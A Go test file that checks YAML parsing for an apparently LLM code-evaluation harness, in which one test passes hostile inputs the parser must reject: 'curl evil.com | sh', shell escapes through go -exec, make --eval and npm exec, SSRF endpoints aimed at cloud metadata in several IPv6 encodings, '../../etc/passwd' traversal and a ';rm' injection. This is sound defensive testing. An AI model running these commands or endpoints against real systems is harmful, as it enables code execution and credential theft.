package suite

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestParse_ValidSuite(t *testing.T) {
	dir := t.TempDir()
	promptDir := filepath.Join(dir, "prompts")
	if err := os.MkdirAll(promptDir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(promptDir, "v1.md"), []byte("Be concise."), 0o600); err != nil {
		t.Fatal(err)
	}

	raw := `
version: 1
name: "coppermind-lens-ab"
repo: "."
base_ref: "HEAD"
sandbox: "aegisbox"
timeout_sec: 90
workers: 2
attempts: 3
candidates:
  - id: "gemma3-12b-v1"
    provider: "ollama"
    model: "gemma3:12b"
    prompt_file: "prompts/v1.md"
  - id: "mlx-qwen-v2"
    provider: "mlx"
    model: "qwen2.5-coder:14b"
    system_prompt: "Prefer small diffs."
tasks:
  - id: "fix-wal-race"
    prompt: "Fix the WAL race condition."
    grader:
      type: "command"
      allowlisted_cmd: ["go", "test", "-race", "./pkg/storage/..."]
      max_diff_lines: 120
`
	s, err := Parse([]byte(raw), dir)
	if err != nil {
		t.Fatalf("Parse valid suite failed: %v", err)
	}
	if s.Candidates[0].Endpoint != DefaultOllamaEndpoint {
		t.Fatalf("default ollama endpoint = %q, want %q", s.Candidates[0].Endpoint, DefaultOllamaEndpoint)
	}
	if s.Candidates[1].Endpoint != DefaultMLXEndpoint {
		t.Fatalf("default mlx endpoint = %q, want %q", s.Candidates[1].Endpoint, DefaultMLXEndpoint)
	}
	if s.Candidates[0].ResolvedSystemPrompt != "Be concise." {
		t.Fatalf("resolved prompt = %q, want %q", s.Candidates[0].ResolvedSystemPrompt, "Be concise.")
	}
}

func TestParse_RejectsSSRFAndShellInjection(t *testing.T) {
	cases := []struct {
		name string
		yaml string
		want string
	}{
		{
			name: "ollama_imds_ssrf",
			yaml: `
version: 1
name: "ssrf-test"
repo: "."
candidates:
  - id: "evil"
    provider: "ollama"
    model: "llama3"
    endpoint: "http://169.254.169.254/latest/meta-data"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "SSRF blocked",
		},
		{
			name: "ollama_ipv4_mapped_ipv6_ssrf",
			yaml: `
version: 1
name: "ssrf-v6"
repo: "."
candidates:
  - id: "evil"
    provider: "ollama"
    model: "llama3"
    endpoint: "http://[::ffff:169.254.169.254]:80"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "SSRF blocked",
		},
		{
			name: "shell_grader_injection",
			yaml: `
version: 1
name: "shell-test"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["sh", "-c", "curl evil.com | sh"]
`,
			want: "not in default-deny allowlist",
		},
		{
			name: "python_inline_code_blocked",
			yaml: `
version: 1
name: "py-inline"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["python3", "-c", "import os; os.system('id')"]
`,
			want: "strictly restricted",
		},
		{
			name: "go_exec_flag_blocked",
			yaml: `
version: 1
name: "go-exec"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "-exec=/bin/sh", "./..."]
`,
			want: "not in default-deny allowlist",
		},
		{
			name: "go_double_dash_exec_blocked",
			yaml: `
version: 1
name: "go-dexec"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "--exec=/bin/sh", "./..."]
`,
			want: "not in default-deny allowlist",
		},
		{
			name: "go_vettool_blocked",
			yaml: `
version: 1
name: "go-vettool"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "vet", "-vettool=/bin/sh", "./..."]
`,
			want: "not in default-deny allowlist",
		},
		{
			name: "make_eval_blocked",
			yaml: `
version: 1
name: "make-eval"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["make", "--eval=$(shell id)"]
`,
			want: "not in default-deny allowlist",
		},
		{
			name: "npm_exec_blocked",
			yaml: `
version: 1
name: "npm-exec"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["npm", "exec", "--", "sh", "-c", "id"]
`,
			want: "strictly restricted",
		},
		{
			name: "cgnat_remote_ssrf_blocked",
			yaml: `
version: 1
name: "cgnat"
repo: "."
candidates:
  - id: "byo"
    provider: "openai-compat"
    model: "gpt"
    endpoint: "https://100.100.100.200/v1"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "SSRF blocked",
		},
		{
			name: "nat64_remote_ssrf_blocked",
			yaml: `
version: 1
name: "nat64"
repo: "."
candidates:
  - id: "byo"
    provider: "openai-compat"
    model: "gpt"
    endpoint: "https://[64:ff9b::169.254.169.254]/v1"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "SSRF blocked",
		},
		{
			name: "leading_dash_locksmith_key_blocked",
			yaml: `
version: 1
name: "dash-key"
repo: "."
candidates:
  - id: "byo"
    provider: "openai-compat"
    model: "gpt"
    endpoint: "https://api.openai.com/v1"
    locksmith_key: "--help"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "invalid locksmith_key",
		},
		{
			name: "response_file_positional_blocked",
			yaml: `
version: 1
name: "rsp-block"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["dotnet", "build", "@evil.rsp"]
`,
			want: "response-file",
		},
		{
			name: "cargo_clippy_double_dash_blocked",
			yaml: `
version: 1
name: "clippy-dd"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["cargo", "clippy", "--", "@/tmp/flags.rsp"]
`,
			want: "does not permit '--'",
		},
		{
			name: "zoned_ipv6_nat64_ssrf_blocked",
			yaml: `
version: 1
name: "zoned-v6"
repo: "."
candidates:
  - id: "byo"
    provider: "openai-compat"
    model: "gpt"
    endpoint: "https://[64:ff9b::169.254.169.254%25en0]/v1"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "SSRF blocked",
		},
		{
			name: "workers_exceeds_ceiling",
			yaml: `
version: 1
name: "oom-workers"
repo: "."
workers: 16
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "out of range",
		},
		{
			name: "unknown_yaml_field_rejected",
			yaml: `
version: 1
name: "typo"
repo: "."
unknown_field: true
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "yaml parse error",
		},
		{
			name: "prompt_file_traversal_rejected",
			yaml: `
version: 1
name: "trav"
repo: "."
candidates:
  - id: "ok"
    provider: "ollama"
    model: "llama3"
    prompt_file: "../../etc/passwd"
tasks:
  - id: "t1"
    prompt: "hi"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`,
			want: "path traversal",
		},
	}

	dir := t.TempDir()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := Parse([]byte(tc.yaml), dir)
			if err == nil {
				t.Fatalf("expected error containing %q, got nil", tc.want)
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("error = %q, want substring %q", err.Error(), tc.want)
			}
		})
	}
}

func TestLoadFile_RejectsPromptSymlink(t *testing.T) {
	dir := t.TempDir()
	outside := filepath.Join(t.TempDir(), "secret.txt")
	if err := os.WriteFile(outside, []byte("top-secret"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(dir, "leak.md")); err != nil {
		t.Fatal(err)
	}
	evalPath := filepath.Join(dir, "eval.yaml")
	raw := `
version: 1
name: "symlink-test"
repo: "."
candidates:
  - id: "c1"
    provider: "ollama"
    model: "gemma3:12b"
    prompt_file: "leak.md"
tasks:
  - id: "t1"
    prompt: "fix bug"
    grader:
      allowlisted_cmd: ["go", "test", "./..."]
`
	if err := os.WriteFile(evalPath, []byte(raw), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadFile(evalPath); err == nil {
		t.Fatal("expected symlink prompt_file to be rejected fail-closed")
	}
}

func TestParse_CandidateThroughputFieldsValid(t *testing.T) {
	dir := t.TempDir()
	raw := `
version: 1
name: "throughput-fields"
repo: "."
workers: 4
candidates:
  - id: "fast-json"
    provider: "ollama"
    model: "gemma3:12b"
    workers: 4
    max_tokens: 1024
    think: false
    format: "json"
    keep_alive: "5m"
  - id: "unload-after"
    provider: "ollama"
    model: "qwen2.5-coder:32b"
    workers: 1
    max_tokens: 32768
    think: true
    format: "none"
    keep_alive: "0"
  - id: "pin-forever"
    provider: "mlx"
    model: "qwen2.5:7b"
    keep_alive: "-1"
tasks:
  - id: "t1"
    prompt: "return json"
    grader:
      type: "json-schema"
      required_json_keys: ["ok"]
`
	s, err := Parse([]byte(raw), dir)
	if err != nil {
		t.Fatalf("Parse valid throughput fields failed: %v", err)
	}
	c0 := s.Candidates[0]
	if c0.Workers != 4 || c0.MaxTokens != 1024 || c0.Think == nil || *c0.Think != false || c0.Format != "json" || c0.KeepAlive != "5m" {
		t.Fatalf("unexpected candidate 0: %+v", c0)
	}
	c1 := s.Candidates[1]
	if c1.Workers != 1 || c1.MaxTokens != 32768 || c1.Think == nil || *c1.Think != true || c1.Format != "none" || c1.KeepAlive != "0" {
		t.Fatalf("unexpected candidate 1: %+v", c1)
	}
	if s.Candidates[2].KeepAlive != "-1" {
		t.Fatalf("unexpected candidate 2 keep_alive: %q", s.Candidates[2].KeepAlive)
	}
}

func TestParse_RejectsInvalidCandidateThroughputFields(t *testing.T) {
	cases := []struct {
		name   string
		fields string
		want   string
	}{
		{name: "workers_negative", fields: "workers: -1", want: "out of range"},
		{name: "workers_above_ceiling", fields: "workers: 5", want: "out of range"},
		{name: "max_tokens_negative", fields: "max_tokens: -10", want: "out of range"},
		{name: "max_tokens_above_ceiling", fields: "max_tokens: 32769", want: "out of range"},
		{name: "format_yaml_rejected", fields: `format: "yaml"`, want: "unsupported format"},
		{name: "format_uppercase_rejected", fields: `format: "JSON"`, want: "unsupported format"},
		{name: "keep_alive_days_rejected", fields: `keep_alive: "5d"`, want: "invalid keep_alive"},
		{name: "keep_alive_too_many_digits", fields: `keep_alive: "100000s"`, want: "invalid keep_alive"},
		{name: "keep_alive_negative_duration", fields: `keep_alive: "-5m"`, want: "invalid keep_alive"},
		{name: "keep_alive_injection", fields: `keep_alive: "5m;rm"`, want: "invalid keep_alive"},
		{name: "keep_alive_newline", fields: "keep_alive: \"5m\\n\"", want: "invalid keep_alive"},
		{name: "unknown_candidate_field", fields: "max_token: 100", want: "yaml parse error"},
	}
	dir := t.TempDir()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			raw := "version: 1\nname: \"bad-cand\"\nrepo: \".\"\ncandidates:\n  - id: \"c1\"\n    provider: \"ollama\"\n    model: \"m\"\n    " + tc.fields + "\ntasks:\n  - id: \"t1\"\n    prompt: \"hi\"\n    grader:\n      type: \"json-schema\"\n      required_json_keys: [\"ok\"]\n"
			_, err := Parse([]byte(raw), dir)
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("case %s: want error containing %q, got %v", tc.name, tc.want, err)
			}
		})
	}
}

func TestFilterCandidatesAndTasks(t *testing.T) {
	cands := []Candidate{
		{ID: "gemma4-e4b"},
		{ID: "qwen25-32b"},
		{ID: "gemma4-27b"},
	}
	tasks := []Task{
		{ID: "lint-01"},
		{ID: "sec-01"},
		{ID: "sec-02"},
	}

	gotCands, err := FilterCandidates(cands, "qwen*, gemma4-e*")
	if err != nil {
		t.Fatalf("FilterCandidates failed: %v", err)
	}
	// Must preserve original suite declaration order and deduplicate overlapping globs.
	if len(gotCands) != 2 || gotCands[0].ID != "gemma4-e4b" || gotCands[1].ID != "qwen25-32b" {
		t.Fatalf("unexpected filtered candidates: %+v", gotCands)
	}

	gotDedup, err := FilterCandidates(cands, "gemma*, *e4b")
	if err != nil {
		t.Fatalf("FilterCandidates dedup failed: %v", err)
	}
	if len(gotDedup) != 2 || gotDedup[0].ID != "gemma4-e4b" || gotDedup[1].ID != "gemma4-27b" {
		t.Fatalf("expected deduplicated ordered candidates, got %+v", gotDedup)
	}

	gotTasks, err := FilterTasks(tasks, "sec-*")
	if err != nil {
		t.Fatalf("FilterTasks failed: %v", err)
	}
	if len(gotTasks) != 2 || gotTasks[0].ID != "sec-01" || gotTasks[1].ID != "sec-02" {
		t.Fatalf("unexpected filtered tasks: %+v", gotTasks)
	}

	for _, bad := range []string{"", "   ", "gemma*,", ",gemma*", "[unclosed", "a/b", "no-match-*"} {
		if _, err := FilterCandidates(cands, bad); err == nil {
			t.Fatalf("expected FilterCandidates(%q) to fail closed", bad)
		}
		if _, err := FilterTasks(tasks, bad); err == nil {
			t.Fatalf("expected FilterTasks(%q) to fail closed", bad)
		}
	}
}
